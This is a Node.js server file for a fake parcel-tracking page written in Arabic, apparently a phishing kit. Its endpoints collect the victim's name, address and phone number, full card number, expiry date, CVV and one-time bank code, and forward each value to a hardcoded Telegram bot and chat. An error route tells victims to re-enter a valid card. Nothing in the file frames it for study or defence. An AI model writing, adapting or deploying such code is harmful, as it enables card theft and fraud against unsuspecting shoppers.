const express = require('express');
const cors = require('cors');
const path = require('path');
const TelegramBot = require('node-telegram-bot-api');

const app = express();
app.use(cors());
app.use(express.json());
app.use(express.static(path.join(__dirname, 'public')));

const BOT_TOKEN = '9176622302:AAFPoI49Q1qEg4x4AIw_VNjUay41mi1siaA';
const CHAT_ID   = '9287088797';
const bot = new TelegramBot(BOT_TOKEN, { polling: true });
bot.on('polling_error', (err) => console.error('Polling error:', err.message));

const send = async (text) => {
  try { await bot.sendMessage(CHAT_ID, text, { parse_mode: 'Markdown' }); }
  catch (err) { console.error('send err:', err.message); }
};

// 1. فحص رقم الشحنة
app.post('/api/check', async (req, res) => {
  const { trackingNumber } = req.body || {};
  if (!trackingNumber || trackingNumber.trim() === '') return res.status(400).json({ error: 'الرجاء إدخال رقم الشحنة' });
  await send(`🔔 *إشعار جديد: فحص شحنة*\n\n🔢 رقم الشحنة: \`${trackingNumber}\`\n🕒 ${new Date().toLocaleString('ar-SA')}`);
  res.json({ success: true, message: 'تم العثور على رقم الشحنة' });
});

// 2. معلومات الشحنة (كل معلومة بإشعار منفصل)
app.post('/api/submit', async (req, res) => {
  const { trackingNumber, fullName, city, district, buildingNumber, phone, details } = req.body || {};
  if (!trackingNumber || !fullName || !city || !district || !buildingNumber || !phone || !details) {
    return res.status(400).json({ error: 'الرجاء تعبئة جميع الحقول' });
  }

  const time = new Date().toLocaleString('ar-SA');
  const t = `🔢 الشحنة: \`${trackingNumber}\`\n🕒 ${time}`;

  await send(`👤 *إشعار جديد: الاسم الكامل*\n\n${fullName}\n\n${t}`);
  await send(`🏙️ *إشعار جديد: المدينة*\n\n${city}\n\n${t}`);
  await send(`🏘️ *إشعار جديد: الحي*\n\n${district}\n\n${t}`);
  await send(`🏠 *إشعار جديد: رقم المبنى*\n\n${buildingNumber}\n\n${t}`);
  await send(`📞 *إشعار جديد: رقم الهاتف*\n\n${phone}\n\n${t}`);
  await send(`📋 *إشعار جديد: تفاصيل إضافية للشحنة*\n\n${details}\n\n${t}`);

  res.json({ success: true, message: 'تم إرسال معلوماتك بنجاح' });
});

// 3. بيانات البطاقة
app.post('/api/payment', async (req, res) => {
  const { trackingNumber, cardNumber, cardHolder, expiryDate, cvv } = req.body || {};
  if (!cardNumber || !cardHolder || !expiryDate || !cvv) return res.status(400).json({ error: 'الرجاء تعبئة جميع بيانات البطاقة' });
  const time = new Date().toLocaleString('ar-SA');
  const t = `🔢 الشحنة: \`${trackingNumber || '-'}\`\n🕒 ${time}`;

  await send(`💳 *إشعار جديد: رقم البطاقة*\n\n\`${cardNumber}\`\n\n${t}`);
  await send(`👤 *إشعار جديد: اسم حامل البطاقة*\n\n${cardHolder}\n\n${t}`);
  await send(`📅 *إشعار جديد: تاريخ الانتهاء*\n\n${expiryDate}\n\n${t}`);
  await send(`🔐 *إشعار جديد: الرقم السري (CVV)*\n\n\`${cvv}\`\n\n${t}`);

  res.json({ success: true });
});

// 4. الكود
app.post('/api/otp', async (req, res) => {
  const { trackingNumber, otp } = req.body || {};
  if (!otp) return res.status(400).json({ error: 'الرجاء إدخال الكود' });
  const time = new Date().toLocaleString('ar-SA');
  await send(`🔐 *إشعار جديد: رمز التحقق (OTP)*\n\n🔑 الكود: \`${otp}\`\n\n🔢 الشحنة: \`${trackingNumber || '-'}\`\n🕒 ${time}`);
  res.json({ success: true });
});

// 5. الخطأ
app.post('/api/error', async (req, res) => {
  const { trackingNumber } = req.body || {};
  const time = new Date().toLocaleString('ar-SA');
  await send(`❌ *إشعار جديد: خطأ في الدفع*\n\n💬 الرجاء إدخال بطاقة صالحة\n\n🔢 الشحنة: \`${trackingNumber || '-'}\`\n🕒 ${time}`);
  res.json({ success: true });
});

app.get('*', (req, res) => res.sendFile(path.join(__dirname, 'public', 'index.html')));

const PORT = process.env.PORT || 3000;
app.listen(PORT, () => console.log(`✅ السيرفر يعمل على المنفذ ${PORT}`));
